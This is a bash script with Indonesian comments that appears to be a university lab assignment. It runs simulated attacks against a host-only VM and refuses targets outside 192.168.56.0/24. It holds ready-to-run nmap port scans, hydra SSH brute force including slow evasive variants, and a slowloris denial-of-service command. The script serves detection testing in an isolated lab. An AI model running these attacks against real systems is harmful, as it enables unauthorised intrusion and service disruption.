#!/usr/bin/env bash
# Skrip simulasi serangan untuk LAB TERISOLASI (tugas kuliah).
# Dijalankan DARI VM Kali, menyerang HANYA VM target di jaringan host-only.
# Menolak berjalan bila target bukan 192.168.56.0/24 (pengaman agar tidak kena
# jaringan sungguhan). Jangan pernah dipakai di luar lab milik sendiri.
set -euo pipefail

TARGET="${1:-192.168.56.10}"
SKENARIO="${2:-}"

if [[ ! "$TARGET" =~ ^192\.168\.56\. ]]; then
  echo "DITOLAK: target '$TARGET' di luar jaringan lab host-only 192.168.56.0/24." >&2
  exit 1
fi

jeda() { echo; read -rp ">> $1 (Enter untuk lanjut) "; }

port_scan_cepat() {  # MITRE T1046
  echo "[*] Port scan cepat (nmap -T4)"
  nmap -T4 -n -Pn --top-ports 200 "$TARGET"
}
port_scan_lambat() { # evasion slow-rate
  echo "[*] Port scan LAMBAT (nmap -T1 --scan-delay 2s) - menguji serangan lambat"
  nmap -T1 -n -Pn --scan-delay 2s --max-retries 1 -p 1-150 "$TARGET"
}
brute_cepat() {      # MITRE T1110
  echo "[*] Brute force SSH cepat (hydra, daftar kata pendek bawaan lab)"
  hydra -L lab/daftar/pengguna.txt -P lab/daftar/sandi.txt -t 4 -f -I ssh://"$TARGET" || true
}
brute_lambat() {     # evasion: 1 utas + jeda
  echo "[*] Brute force SSH LAMBAT (hydra -t 1 -W 6) - menguji serangan lambat"
  hydra -L lab/daftar/pengguna.txt -P lab/daftar/sandi.txt -t 1 -W 6 -f -I ssh://"$TARGET" || true
}
slowloris() {        # MITRE T1499, opsional
  echo "[*] Slowloris (slowhttptest) selama 120 detik"
  slowhttptest -c 500 -H -i 10 -r 20 -t GET -u "http://$TARGET/" -x 24 -p 3 -l 120 || true
}

case "$SKENARIO" in
  port_scan)   port_scan_cepat ;;
  port_scan_lambat) port_scan_lambat ;;
  brute_force) brute_cepat ;;
  brute_force_lambat) brute_lambat ;;
  slowloris)   slowloris ;;
  "")
    cat <<MENU
Pemakaian: $0 <target> <skenario>
Skenario: port_scan | port_scan_lambat | brute_force | brute_force_lambat | slowloris
MENU
    ;;
  *) echo "Skenario tidak dikenal: $SKENARIO" >&2; exit 1 ;;
esac
